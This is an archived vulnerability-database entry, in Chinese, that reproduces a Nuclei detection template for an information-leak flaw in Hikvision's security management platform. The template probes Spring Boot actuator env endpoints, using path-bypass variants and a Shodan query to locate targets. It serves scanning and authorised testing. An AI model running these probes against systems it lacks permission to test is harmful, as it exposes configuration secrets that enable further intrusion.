---
title: 'hikvision-env: Hikvision Springboot Env Actuator - Detect'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: Hikvision Springboot Env Actuator
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/hikvision-env.yaml
biupoc_url: https://poc.biu.life/ti/NVbqwKs3CzpaUWNtR3kVhzkLCiqr4kyye-zJoFc6h0d8x3HBofZ58dEHvGE6Dfx4HepN7anoUiJ563YJhRqMTpvMOb498xlKA2U
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/7983
- https://s4e.io/tools/hikvision-springboot-env-actuator-configuration-disclosure-scanner
- https://beaglesecurity.com/blog/vulnerability/detect-springboot-env-actuator.html
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/spring-boot-actuator-endpoint-detected
- https://github.com/luse29/HiKVISION-env-Information-leakage
- https://infosecwriteups.com/actuator-unleashed-a-guide-to-finding-and-exploiting-spring-boot-actuator-endpoints-29252dcd9d79
- https://docs.spring.io/spring-boot/reference/actuator/endpoints.html
---

# hikvision-env: Hikvision Springboot Env Actuator - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NVbqwKs3CzpaUWNtR3kVhzkLCiqr4kyye-zJoFc6h0d8x3HBofZ58dEHvGE6Dfx4HepN7anoUiJ563YJhRqMTpvMOb498xlKA2U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hikvision Springboot Env Actuator
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The HIKVISION comprehensive security management platform has information leakage vulnerabilities, through which attackers can obtain sensitive information such as environment env for further attacks

## PoC

```yaml
id: hikvision-env

info:
  name: Hikvision Springboot Env Actuator - Detect
  author: SleepingBag945
  severity: high
  description: |
    The HIKVISION comprehensive security management platform has information leakage vulnerabilities, through which attackers can obtain sensitive information such as environment env for further attacks
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/iot/HIKVISION/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20env%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 5
    shodan-query: app="HIKVISION-综合安防管理平台"
  tags: misconfig,hikvision,springboot,env,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/artemis/env"
      - "{{BaseURL}}/artemis-portal/artemis/env"
      - "{{BaseURL}}/artemis/actuator/env"
      - "{{BaseURL}}/artemis;/env;"
      - "{{BaseURL}}/artemis/1/..;/env"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "applicationConfig"
          - "activeProfiles"
        condition: or

      - type: word
        part: body
        words:
          - "server.port"
          - "local.server.port"
        condition: or

      - type: word
        part: header
        words:
          - "application/json"
          - "application/vnd.spring-boot.actuator"
          - "application/vnd.spring-boot.actuator.v1+json"
          - "application/vnd.spring-boot.actuator.v2+json"
          - "application/vnd.spring-boot.actuator.v3+json"
        condition: or

      - type: status
        status:
          - 200
# digest: 490a004630440220062c747a525c371f73ba8278f1fd566ea926441e1a147702fcff78c220706a950220457ac9e4ebbfaff520bdb7e1df2a95a1de81503bc419042e71ff9871b8a36e5e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hikvision-env-hikvision-springboot-env-actuator-detect.yaml`](../../pocs/2025/2025_hikvision-env-hikvision-springboot-env-actuator-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/hikvision-env.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7983
- https://s4e.io/tools/hikvision-springboot-env-actuator-configuration-disclosure-scanner
- https://beaglesecurity.com/blog/vulnerability/detect-springboot-env-actuator.html
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/spring-boot-actuator-endpoint-detected
- https://github.com/luse29/HiKVISION-env-Information-leakage
- https://infosecwriteups.com/actuator-unleashed-a-guide-to-finding-and-exploiting-spring-boot-actuator-endpoints-29252dcd9d79
- https://docs.spring.io/spring-boot/reference/actuator/endpoints.html
